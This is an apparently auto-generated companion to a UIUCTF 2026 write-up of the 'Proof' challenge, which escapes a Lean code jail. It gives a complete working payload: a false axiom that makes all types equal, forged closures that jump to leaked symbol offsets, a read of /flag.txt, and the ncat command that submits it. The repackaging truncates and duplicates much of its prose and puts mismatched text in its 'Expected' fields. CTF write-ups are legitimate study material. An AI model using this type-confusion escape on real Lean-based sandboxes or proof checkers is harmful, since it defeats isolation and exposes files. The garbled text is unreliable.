# UIUCTF 2026 — Proof Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E5FF4DB6275029C`
> Repository: hax1ng/uiuctf-2026-writeups
> Original path: misc/proof/README.md
> Source: https://github.com/hax1ng/uiuctf-2026-writeups/blob/b3ee08da5a04db5828617505e4af432a7508dd9d/misc/proof/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The challenge jokes that we need to prove the Riemann hypothesis in Lean. Thankfully, we do not actually have to solve one of mathematics' most famous unsolved problems. The server really asks us for a safe-looking Lean function: It then checks that our code does not use obvious escape hatches such as unsafeCast, IO, System, unsafe, extern, or sorry. The mistake is that it still allows us to declare any axiom we want. We declare that any two types are equal, use that fake equality to cast values between unrelated types, and turn ordinary Lean objects into fake function pointers. That lets the final program call Lean's internal file and output routines without ever mentioning those forbidden

## Concept

Reproduce the documented solution for UIUCTF 2026 — Proof Writeup and recover the flag.

## Objective

Reproduce the documented solution for UIUCTF 2026 — Proof Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/3 snippets parsed; none executed.

## Indicators

- The short version
- What the server does
- What the checker blocks
- The hole: arbitrary axioms

## Tools

python, file, docker

## Phases

### analysis: The short version

The challenge jokes that we need to prove the Riemann hypothesis in Lean. Thankfully, we do not actually have to solve one of mathematics' most famous unsolved problems. The server really asks us for a safe-looking Lean function: It then checks that our code does not use obvious escape hatches such as unsafeCast, IO, System, unsafe, extern, or sorry. The mistake is that it still allows us to declare any axiom we want. We declare that any two types are equal, use that fake equality to cast values

Documented artifact:
entry : Nat -> Nat

**Expected:** output routines without ever mentioning those forbidden routines as Lean dependencies.

### analysis: What the server does

The handout includes the whole service, so there is no need to guess. In simplified form, it: 1. reads a Base64-encoded Lean source file; 2. rejects suspicious words with a Python regex; 3. compiles our file as a module named Submission; 4. imports it into Check.lean and inspects all of its declarations; 5. generates a small Main.lean that calls entry 0; 6. compiles and links everything into a native executable; and 7. returns only that executable's stdout. The generated main function is essenti

```lean
def main : IO Unit := do
  IO.println "[jail] calling entry..."
  let r := entry 0
  IO.println s!"[jail] entry returned: {r}"
```

**Expected:** returns only that executable's stdout.

### analysis: What the checker blocks

Check.lean confirms that entry: was defined in our submitted module; has exactly the type Nat -> Nat; and is marked safe by Lean. It also walks through the dependencies of every declaration in our module. It rejects dependencies whose names begin with roots such as: It separately rejects unsafeCast, withPtrEq, sorryAx, unsafe or partial declarations, externs, initializers, exports, and compiler implementation tricks. At first this seems thorough: even if we hide an IO call inside another definit

**Expected:** IO, EIO, BaseIO, ST, EST, System, Task, Runtime, Lean

### analysis: The hole: arbitrary axioms

Lean lets a programmer introduce an axiom: a statement accepted without a proof. Axioms can be perfectly legitimate when formalizing mathematics, but accepting completely arbitrary axioms from an attacker is dangerous. The checker never rejects axiom declarations, so we submit this: In plain English, this says: Pick any two types whatsoever. I promise they are the same type. That is obviously false, but Lean accepts it because we labeled it as an axiom. We then use the ordinary, safe cast functi

Documented artifact:
axiom badEq {a b : Type} : a = b

### analysis: The hole: arbitrary axioms (command 2)

Lean lets a programmer introduce an axiom: a statement accepted without a proof. Axioms can be perfectly legitimate when formalizing mathematics, but accepting completely arbitrary axioms from an attacker is dangerous. The checker never rejects axiom declarations, so we submit this: In plain English, this says: Pick any two types whatsoever. I promise they are the same type. That is obviously false, but Lean accepts it because we labeled it as an axiom. We then use the ordinary, safe cast functi

Documented artifact:
@[noinline] def change {a b : Type} (x : a) : b := cast badEq x

### analysis: A tiny bit of Lean object layout

A Lean function value is a closure object. On this 64-bit Lean release, the useful beginning of a closure looks like this: Now consider this innocent structure: Its two scalar fields land at offsets +0x08 and +0x10—exactly where the closure stores its code address and arity information. Thanks to change, we can view a real function as this structure: This leaks the native address of the boxed Nat.add function from the running executable. Why leak an address instead of hardcoding one? The executa

Documented artifact:
structure ClosureLayout where
  address : UInt64
  shape : UInt64

**Expected:** +0x00  Lean object header
+0x08  native code address
+0x10  closure arity/fixed-argument information

### analysis: A tiny bit of Lean object layout (command 2)

A Lean function value is a closure object. On this 64-bit Lean release, the useful beginning of a closure looks like this: Now consider this innocent structure: Its two scalar fields land at offsets +0x08 and +0x10—exactly where the closure stores its code address and arity information. Thanks to change, we can view a real function as this structure: This leaks the native address of the boxed Nat.add function from the running executable. Why leak an address instead of hardcoding one? The executa

```lean
def functionAddress : UInt64 :=
  let f := Nat.add 1
  let layout : ClosureLayout := change f
  layout.address
```

**Expected:** +0x00  Lean object header
+0x08  native code address
+0x10  closure arity/fixed-argument information

### analysis: Forging callable functions

The reverse trick is just as useful. We construct a ClosureLayout containing a chosen code address and arity, then cast it into a Lean function: These are fake closures. Calling one makes the CPU jump to the address stored in p. Using the exact Lean 4.26.0-rc2 toolchain from the handout, the required symbol distances are: These were not guessed. verify_solve.sh rebuilds the exact executable, reads its symbols with nm, and checks all three differences automatically. I also reproduced them in a cl

```lean
def forge3 {a b c d : Type} (p : UInt64) : a -> b -> c -> d :=
  change (ClosureLayout.mk p 3)

def forge2 {a b c : Type} (p : UInt64) : a -> b -> c :=
  change (ClosureLayout.mk p 2)

def forge1 {a b : Type} (p : UInt64) : a -> b :=
  change (ClosureLayout.mk p 1)
```

**Expected:** l_IO_getStdout___boxed          - l_Nat_add___boxed = 0x192400
l_IO_FS_Handle_mk___boxed       - l_Nat_add___boxed = 0x1927c0
l_IO_FS_Handle_getLine___boxed  - l_Nat_add___boxed = 0x192a60

### analysis: Complete payload

This is the submitted solve.lean:

```lean
axiom badEq {a b : Type} : a = b

@[noinline] def change {a b : Type} (x : a) : b := cast badEq x

structure ClosureLayout where
  address : UInt64
  shape : UInt64

structure StreamLayout where
  one : ByteArray
  two : ByteArray
  three : ByteArray
  four : ByteArray
  five : ByteArray
  six : ByteArray

inductive Answer (a : Type) where
  | ok : a -> Answer a
  | err : a -> Answer a

def functionAddress : UInt64 :=
  let f := Nat.add 1
  let layout : ClosureLayout := change f
  layout.address

def forge3 {a b c d : Type} (p : UInt64) : a -> b -> c -> d :=
  change (ClosureLayout.mk p 3)

def forge2 {a b c : Type} (p : UInt64) : a -> b -> c :=
  change (ClosureLayout.mk p 2)

def forge1 {a b : Type} (p : UInt64) : a -> b :=
  change (ClosureLayout.mk p 1)

def entry (_ : Nat) : Nat :=
  let base := functionAddress
  let openFile : String -> UInt8 -> Nat -> Answer ByteArray :=
    forge3 (base + 0x1927c0)
  match openFile "/flag.txt" 0 0 with
  | .err _ => 1
  | .ok h =>
    let getLine : ByteArray -> Nat -> Answer String :=
      forge2 (base + 0x192a60)
    match getLine h 0 with
    | .err _ => 2
    | .ok s =>
      let getOut : Nat -> StreamLayout := forge1 (base + 0x192400)
      let out := getOut 0
      let put : String -> Nat -> Answer Nat := change out.five
      match put s 0 with
      | .err _ => 3
      | .ok _ => 0
```

### analysis: Local verification

The repository contains a full verification helper: It checks all of the important assumptions instead of trusting them: the source does not match the jail's forbidden regex; Lean 4.26.0-rc2 compiles it; the original Check.lean accepts it; the native executable links; all three symbol offsets still match the constants in the payload; and a local test flag appears on stdout while entry returns 0. This matters because even a small edit can shift native symbols. Rebuilding and checking the exact pa

```bash
./verify_solve.sh
```

**Expected:** returns 0.

### exploitation: Remote solve

The convenient wrapper is: Its core command is: The successful response was: So the final flag is:

```bash
./solve_remote.sh
```

**Expected:** [jail] calling entry...
[jail] entry returned: 0
Submission Recieved! We will check correctness of the statement and send the flag in 3-5 business days.
...

### exploitation: Remote solve (command 2)

The convenient wrapper is: Its core command is: The successful response was: So the final flag is:

```bash
(base64 -w0 solve.lean; echo) \
  | ncat --ssl --no-shutdown proof.chal.uiuc.tf 1337
```

**Expected:** [jail] calling entry...
[jail] entry returned: 0
Submission Recieved! We will check correctness of the statement and send the flag in 3-5 business days.
...

## Source

- Repository: `hax1ng/uiuctf-2026-writeups`
- Path: `misc/proof/README.md`
- Commit: `b3ee08da5a04db5828617505e4af432a7508dd9d`
- URL: https://github.com/hax1ng/uiuctf-2026-writeups/blob/b3ee08da5a04db5828617505e4af432a7508dd9d/misc/proof/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
